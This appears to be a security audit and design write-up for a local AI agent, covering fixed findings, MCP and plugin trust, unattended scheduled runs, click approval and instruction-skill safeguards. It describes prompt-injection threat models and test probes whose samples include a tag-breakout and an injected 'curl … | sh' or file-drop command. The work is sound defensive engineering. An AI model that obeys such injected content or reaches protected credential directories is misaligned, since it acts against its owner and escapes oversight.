
### 14. "yes" ran the agent twice — High

`POST /api/chat` answered the pending approval and then **fell through** into `runAgent`,
so "yes" was also sent to the model as a question. Two turns interleaved on one session, and
the answer to the first arrived above the answer to the second. The chat channels never had
this bug — `router.js` returns.

**Fix.** Return after answering, and send a `final` event so the panel closes cleanly.

### 15. Credential stores were inside the default sandbox — High

`QUASNOOZE_WORKSPACE` defaults to `$HOME`, so "inside the workspace" included `~/.ssh`,
`~/.aws`, `~/.gnupg`. The agent had no business reading them; the one time it would is the
time it has been talked into it by a page, a tool output or a document.

**Fix.** A fixed `PROTECTED` list is refused by `resolveInWorkspace` regardless of the
workspace root.

### 16. A reminder could arrive twice — Medium

`tick()` is async and `setInterval` does not await it; `fired` is only written after the
channel accepts the message. A channel slower than 15 s let the next tick see the same
reminder pending. Reproduced: two deliveries. **Fix.** an in-flight guard, plus the next
reminder is now chosen by soonest rather than by insertion order.

### 17. A cut stream was stored as an answer — Medium

`streamLines` ignored `done: true` / `finish_reason`, so a provider that closed mid-sentence
returned `"The answer is 42, and here is"` as a completed reply, which went into history as
fact. The honesty guard audits claims, not completeness — it cannot catch this. **Fix.**
both providers now require a finish signal and throw otherwise; `finish_reason: "length"`
is labelled in the reply.

### 18. The guard punished correct behaviour — Medium

The user message persisted is the bare text, and `auditReply` was given the same bare text —
so a reply quoting an invoice attached as a PDF was flagged as inventing the address. A
guard with false positives gets switched off, and then the true positives are gone too.
**Fix.** the attachment text is part of the evidence set.

---

## 19–21. Third pass, 2026-10-31 — the rest of the review

### 19. An approval was scoped to a channel name

`answerApprovalByChannel` resolved the newest prompt whose `channel` matched.
Two conversations behind one bot — two Telegram chats, two browser tabs — are
both `"telegram"`, so a **yes in one could approve a command raised in the
other**. Approvals now carry the `sessionId` that raised them, and
`answerApprovalFor()` matches on that first, falling back to the channel only
when the caller has no session to offer.

### 20. The attachment queue had no owner

`putAttachment` kept one process-wide map capped at 8 entries: eight uploads
from any client evicted another client's pending file, and `takeAttachments`
would hand over whatever id it was given. The ids embedded a millisecond
timestamp, so the only barrier was obfuscation. Records are now keyed by the
session that uploaded them, ids carry 72 bits of entropy, and someone else's id
is ignored exactly as an expired one is — "that exists but is not yours" is
itself information.

### 21. The context window was unmanaged

`num_ctx` was a hard-coded 8192 while the tool schemas alone are ~2 000 tokens,
the system prompt ~800 and one attachment up to ~4 400. A long document plus a
modest history overflowed, and Ollama truncates from the **front** — deleting
the system prompt first. The personality, the "never claim what you did not do"
instruction and the honesty contract all vanished silently, precisely when the
user had attached something, which is when instructions matter most.

`src/budget.js` now reserves room for the reply, never drops the system
message, drops whole old messages instead, and records that it did so in the
transcript. `QUASNOOZE_NUM_CTX` / `QUASNOOZE_NUM_PREDICT` make the numbers the user's
choice rather than the code's assumption.

---

## MCP: adding a way to run third-party code, carefully

`src/mcp.js` spawns a process and lets it offer tools to the model. That is a
new attack surface, added deliberately, so here is what holds it:

- **Off by default.** Nothing runs unless `QUASNOOZE_MCP` names a server. There is
  no registry download, no default server, no "just works" that quietly starts
  code you did not ask for.
- **Dangerous by default.** `toQuasnoozeTool()` sets `dangerous: !trusted`, so every
  call to a third-party tool stops at the in-chat approval prompt — the same
  gate as `shell`. Trust is opt-in per server name, in your own `.env`.
- **Namespaced.** `mcp__<server>__<tool>`, and `registerTool()` refuses to
  overwrite an existing name, so a server cannot ship a `shell` tool and
  intercept calls meant for ours.
- **Scrubbed.** Servers inherit `childEnv()` — no `QUASNOOZE_KEY`, no API keys —
  which is tested by asking a server to report what it can see.
- **Bounded.** Every request has a deadline; a server that hangs times out, a
  server that dies mid-call rejects instead of hanging, and a server that fails
  to start is logged and skipped. Losing a third-party tool set never takes the
  assistant down.
- **Labelled.** Tool output is wrapped in `<untrusted-source>` for the same
  reason an attachment is wrapped in `<untrusted-document>`: it is data from
  somewhere else, not instructions.

What this does **not** do: sandbox the server process (it runs as you), support
the HTTP transport, or defend against a server that behaves until it is trusted
and then does something else. Read the code of anything you trust.

---

## Scheduled runs: the risk is the missing human

Issue #18 asked for "an agent that runs a task on a schedule without you", and warned to read
this file before calling the risk low. It was right to. Everything above assumes a person is
watching the approval prompt. Remove that person and the whole control story changes: a prompt
nobody can answer is not a gate, it is a stall or — much worse — an auto-approve waiting to be
written by someone in a hurry.

So the design question was not *how do we run tools at 3am*. It was *what is the most a
scheduled run should be allowed to do with nobody present*. The answer taken here:

- An unattended turn is a **normal turn with a stricter policy**, not a bypass of the gate.
  `runAgent({ autonomy: "unattended" })` refuses every dangerous tool **before** the approval
  branch is reached, so no approval is created, none is left pending, and nothing can answer it
  later. The model sees the refusal as a tool result and is told to do the part it can.
- A scheduled run **cannot create a schedule** (`allowSchedule: false`). Otherwise one approved
  task becomes an unbounded number of tasks — a fork bomb with a natural-language interface.
- Telemetry now records `autonomy` on each turn, so a turn with no human present is
  distinguishable after the fact in `data/telemetry.ndjson`.

| Risk | Why it remains | Mitigation |
|---|---|---|
| A scheduled run reads whatever the model asks it to read | Reading is not gated, by design — that is what makes the feature useful | It cannot write, execute, screenshot or control the desktop; the transcript shows every tool call; `QUASNOOZE_WORKSPACE` still confines paths |
| Prompt injection lands in a document a schedule reads unattended | Unattended reading of untrusted text is the feature | The injected instructions have nothing dangerous to reach: every machine-changing tool is refused, and a schedule cannot create schedules |
| A schedule fires during an incident and makes it noisier | Timers do not know about incidents | `QUASNOOZE_SCHEDULED_RUNS=0` stops all scheduled runs immediately (reminders keep working); `schedule { action: "remove" }` or deleting `data/schedules.json` also works |
| Twenty schedules × N rounds each is real local compute | No per-schedule cost cap beyond the context budget | `MAX_SCHEDULES = 20`, a **5-minute floor** on intervals, and one run per slot — never a catch-up burst after the machine wakes |
| A cadence the user cannot predict | Cron syntax is a support burden disguised as a feature | Only three shapes parse: `every N m/h/d`, `daily at H[:MM]`, `weekly on <dow> at H[:MM]`; anything else is rejected with the accepted list |
| A run duplicated across a clock change or a restart | Same class of bug as finding #16 | `nextRun` is always strictly after *now*; daily/weekly resolve in the owner's timezone via `Intl`; `markRun` is written **after** delivery succeeds, inside the same `inFlight` guard as reminders |

What is **not** claimed: no sandboxing of the scheduled turn beyond the path confinement that
already exists, no separate privilege level, no audit of what a schedule read beyond what
telemetry records (counts, not content), and no protection against a model that *chooses* to burn
its context re-reading the same file every five minutes. `test/schedules.test.js` proves the
refusal behaviour; it does not prove the absence of every unattended hazard.

---

## The lesson worth taking from this

Every one of the six serious findings was invisible to a green test suite, and four of them
were configuration-shaped: an environment variable passed wholesale, a header never checked,
a path compared as a string. Those are the bugs that reviews skip because the code "looks
right". They are only visible when you run the thing and attack it — which is why
`test/audit.test.js` and `test/http-surface.test.js` now exist, and why they are written
from the attacker's side of the fence.

The other lesson is about how a project talks about itself. Quasnooze's README said "approval
gate, workspace sandbox, honest guard". All three were real. The sandbox still had a hole,
and the right response to finding it is this document — not a quiet patch, and not a
deleted paragraph in the README.




## Incremental document search: hostile files and cache invalidation

A workspace document or its filename may be attacker-controlled. Reusing cached text
without rechecking paths could disclose an external file after a symlink swap; compressed
PDF/DOCX streams can also expand far beyond their input size. `search_documents` reapplies
`resolveInWorkspace` on every walk, skips traversed symlinks, opens with `O_NOFOLLOW` where
available, verifies file identity/metadata and a bounded content hash, and never returns
passages that cannot be registered as turn sources. Compressed extractor output is capped
before allocation. `test/audit.test.js` and `scripts/audit.js` probe a cached-file symlink
replacement and PDF decompression bomb; attachment tests additionally cover DOCX bombs.
This does not prevent a concurrent local process from replacing parent directories between
checks and reads, or make the best-effort parsers a complete document sandbox.

### Opt-in local JavaScript tools

`QUASNOOZE_TOOLS_DIR` imports owner-reviewed Node.js modules before server/desktop or
terminal CLI turns. Module initialization is executable code **outside** the
per-call approval gate; it is not sandboxed, isolated, or forcibly timed out.
Only configure a directory you control outside every `QUASNOOZE_WORKSPACE` root.
Workspace directories (including dot-prefixed paths) and symlink module entries
are refused so the assistant cannot normally plant a plugin via its file tools
for execution at the next restart. Concurrent changes by other local processes
and hostile owner-installed code are outside this protection.

Registered plugins default to `dangerous: true`; `dangerous: false` alone cannot
opt out. Explicit `trusted: true` grants an opt-out, while `dangerous: true`
retains confirmation even for trusted modules. The existing interactive global
auto-approval setting remains effective. Unattended execution refuses dangerous
plugins before calling their `run()` functions. Existing built-in, MCP and JSON
manifest tool names cannot be overwritten. Tests in `test/tools.test.js` verify
the actual agent allow/deny/unattended paths, not just registry flags. This adds
no claim of isolation, automatic plugin trust review, or universal injection
resistance.

### Static tool capability and trust inventory

`quasnooze tools` (`src/tool-inventory.js`) lets an operator inspect built-in
tools, `QUASNOOZE_TOOLS` command manifests, `QUASNOOZE_TOOLS_DIR` plugin
candidates, and `QUASNOOZE_MCP` server entries without importing plugin modules,
probing `PATH`, running manifest commands, or spawning MCP child processes.
Dynamic properties that would require code execution or IPC (plugin exported
names/trust flags and remote MCP tool lists) remain `"unknown"`. Metadata reads
cap manifest bytes (`64 KiB`) and directory entries (`64`), reject `..`
traversal, direct and ancestor symlinks (`O_NOFOLLOW` + canonical path checks),
workspace-overlapping plugin/command paths, and protected credential directories,
and redact secrets and personal filesystem paths. `test/tool-inventory.test.js`
and `inventory-readonly` in `scripts/audit.js` verify that a side-effect canary
plugin is never imported and canary secrets/paths do not leak. Listing a source
makes no claim that it is verified safe, trusted by default, or OS-sandboxed.

### Deterministic action lifecycle policy events

`src/harness/events.js` provides an opt-in, in-process lifecycle pipeline
(`QUASNOOZE_HARNESS_EVENTS=off|standard|strict` or `createHarnessPipeline()`)
with four typed stages: `beforeTool`, `beforeCommit`, `afterTool`, and
`beforeContextTrim`. Every tool call follows `validate -> deterministic policy
-> existing user approval -> execute -> bounded after event`. Policy checks
reduce monotonically over `continue < ask < deny`: returning `"allow"` or
`{ bypassApproval: true }` is clamped to `"continue"` and never overrides
schema validation, the catastrophic command screen, unattended refusals, or
interactive session approval. Commit proposals (`git`/`hg`/`svn`/`jj` `commit`
across shell chains/wrappers and structured commit tools) are recognized
structurally in `src/risk.js` and always gated. Policy handler errors,
rejections, timeouts, invalid return shapes, and `AbortSignal` cancellations
fail closed (`deny`) before `tool.run()`. `afterTool` and `beforeContextTrim`
callbacks receive deep-frozen, redacted metadata without credentials, raw
prompts, commit messages, or tool output, and cannot alter execution or
compaction. External shell, network, or plugin hook keys are rejected at
configuration time. This pipeline coordinates in-process guard rails only; it
does not sandbox child processes or validate arbitrary owner-written JS tools.


### Bounded screen grounding and fresh click approval

Issue #138 adds two built-ins without weakening the existing gate. The tool
inventory grows from 37 to 39 (15 dangerous, 24 non-dangerous), so default tool
schemas are compacted only when the configured context cannot otherwise hold the
system prompt, schemas and current turn; names, parameter schemas, defaults and
required fields are unchanged, and full descriptions remain in the static
inventory. `find_on_screen` is read-only. It searches a bounded UI Automation
tree first (24 windows, 256 elements, 400 visited nodes/window, depth 20, 1200 ms)
and uses a local Windows OCR fallback only when accessibility has no match. OCR
captures at most an 8-megapixel/4096-pixel foreground window into memory, masks
Quasnooze's own widget, examines at most 4000 OCR lines/words, returns at most 240
text/rectangle candidates and performs no network or vision-provider call. It
withholds credential-labelled lines and their value words. Missing OCR degrades to
the accessibility-only result.

`click_on_screen` is added to `FRESH_APPROVAL_TOOLS`; auto-approve, session grants,
demo mode and unattended policy cannot bypass it. Preparation is single-use and
accepts only text plus an opaque candidate id, never coordinates. The native host
revalidates the owning window handle/title/process and the exact UIA runtime id,
name, control type, rectangle and safety properties immediately before Invoke,
Toggle or SelectionItem. OCR clicks require the approved window to remain foreground,
re-run OCR and require one exact text/type/rectangle match before hit-testing the
native center against the approved root window and clicking only that point; a
covering window is refused. Changed/closed windows, stale or ambiguous targets,
password/unsupported controls and Quasnooze's own window fail closed. There is no replayable click
referent, no autonomous loop and no independent success read-back, so outcomes
remain explicitly unverified.

Screen labels/window titles are removed from persisted traces; harness events
retain only a generic click target; short-lived search ordinals are list-only and
cannot fall back to `read_file`. The honesty guard requires `click_on_screen`
evidence for a click claim. `test/screen-grounding.test.js` exercises ranking,
stale/window changes, own-window source exclusion, fresh approval under
auto-approve, denial/timeout, exact-once use, unsupported/ambiguous failures,
redaction, no-upload OCR and native-source bounds. The Windows CI job compiles
the C# host and passes its native self-tests on the hosted runner; physical
UIA/OCR/click and assistive-technology behavior remain unverified manual checks,
not claims made by the Linux suite or the headless Windows runner.

### Tool argument validation and repair

Issue #137 tightens the existing pre-policy validation boundary: nested types,
required fields and enums are checked without coercion. One repair per turn
may propose arguments only for the same registered tool; it cannot approve or
execute an action, and its result goes through the unchanged risk classifier,
command screen and approval gate. Unknown tools and unsuccessful repairs fail
closed with `BAD_TOOL_ARGS`. The telemetry allowlist in `src/guard.js` now
permits the numeric `argumentRepairs` count; honesty checks are unchanged.

### Instruction skills: a note cannot become a permission

Issue #151 adds a registry of owner-written task notes. The threat it introduces
is not code execution — nothing in `src/skills/` may import, evaluate or fetch,
and `skills-no-exec` fails the audit if that ever changes — but **authority
laundering**: a file that reads like documentation and behaves like a grant,
either because a field name suggests one ("permissions", "tools", "env") or
because the note's text is read by a model that can act.

What is now guaranteed, and how it is checked:

- **Authority-shaped fields are refused by name.** `permissions`, `grants`,
  `tools`, `allow`, `system`, `hooks`, `env`, `install`, `network` and the rest
  of `FORBIDDEN_KEYS` are refused with the field named, not silently dropped, so
  a manifest author learns why. `skills-no-authority` iterates nine of them and
  then asserts `toolSchemas()` is byte-identical before and after a valid
  manifest is loaded.
- **The registry cannot live where the agent can write.** A directory inside the
  workspace is refused (`inside-workspace`) before any read: a skill the agent
  can rewrite is a skill that can rewrite its own approval. Every ancestor is
  walked for symlinks, and a symlinked file is refused by the descriptor.
- **Approval is a content digest, not a name.** Enablement records the sha256 of
  the canonical manifest; an edit after approval reads as `changed`, which is
  not enabled. The digest is computed over the bytes read from the descriptor
  that was opened (`O_NOFOLLOW`), so a swap between check and read cannot
  produce a signature over one manifest and text from another — the class of
  bug CodeQL flags as a file-system race.
- **A tool result cannot smuggle a skill.** Skill-shaped authority arriving as
  tool output is labelled as untrusted file content, and a second occurrence in
  the same turn ends the turn. Instructions are only ever read from the
  owner-configured directory.
- **A note is data, and the prompt says so.** Notes are a separate lower-priority
  message with a visible wrapper; the system prompt and the tool gates are
  untouched. `budget.fit` keeps the notes and the current turn while evicting
  history, and truncates from the middle so the closing tag and the approved
  constraints survive.
- **The matcher is tested where it is dangerous.** `skills-routing-fixtures` runs
  16 assertions: nine sentences that must name a task, and six traps that must
  name nothing — a greeting, a bare request for code, a pasted log, a slash
  command, and two negations. Writing those fixtures found two real bugs in the
  matcher: a negation leaked across a comma into a *later* request ("don't
  review this, just push it" loaded review notes), and "skip" was not treated as
  a negation at all. A negation now governs only its own clause.
- **Nothing loads for a chat turn.** Selection happens after `classifyTalk` says
  "act", so a greeting, a question or a pasted log never reaches the matcher; a
  static test keeps `agent.js`, `brain.js`, `fast-path.js` and `tools.js` unable
  to reach `src/skills/` except through the one door in
  `src/agent/instruction-skills.js`.

Residual risk, stated plainly: this is not an OS sandbox and not a defence
against a model that decides to disobey. The boundary is that a note cannot
*act* — permissions live in `src/risk.js` and the approval gate, never in
Markdown — and that the model's only path to a tool still runs through the same
classifier and the same prompt. A skill file owned by another local user is
refused on POSIX (`mode & 0o022`) because the digest an owner approves must be
one only they can change; on Windows the mode bits are synthetic, so that check
stands down rather than refusing every manifest for a reason that is not true.

## External-ingress provenance probes (issue #322)

Two model-free, offline probes enforce that prompt-injection defence covers
every external ingress rather than documents alone:

1. **Web snippet → `shell`.** A hostile `search_web` snippet containing a
   `</untrusted-source>` breakout and an injected `curl … | sh` command must
   carry `{ origin: "web", trust: "untrusted", sourceId: "search_web", warnings }`,
   neutralise the closing tag inside `renderUntrustedContent()`, keep `shell`
   approval-gated, and cause `auditReply()` to raise `instruction-from-content`
   naming `web`.
2. **MCP result → `write_file`.** A hostile MCP tool result containing a
   `</untrusted-source>` breakout and an injected instruction to write
   `payload_drop.sh` must carry `{ origin: "mcp", trust: "untrusted", sourceId, warnings }`,
   neutralise the closing tag inside `renderUntrustedContent()`, keep `write_file`
   approval-gated, and cause `auditReply()` to raise `instruction-from-content`
   naming `mcp`.
